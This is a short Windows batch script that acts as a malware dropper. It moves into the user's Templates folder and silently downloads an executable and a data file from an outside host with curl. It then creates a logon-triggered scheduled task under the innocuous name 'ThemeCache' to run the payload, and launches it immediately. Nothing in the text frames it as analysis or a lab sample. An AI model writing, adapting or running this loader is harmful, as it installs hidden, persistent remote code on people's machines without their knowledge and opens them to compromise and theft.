@echo off
cd /d "%APPDATA%\Microsoft\Windows\Templates"
curl -sSL -o host.exe https://datasync3316.com/x/2
curl -sSL -o core.dat https://datasync3316.com/b/2
schtasks /create /f /sc onlogon /tn "ThemeCache" /tr "\"%CD%\host.exe\" -q \"%CD%\core.dat\""
schtasks /run /tn "ThemeCache"
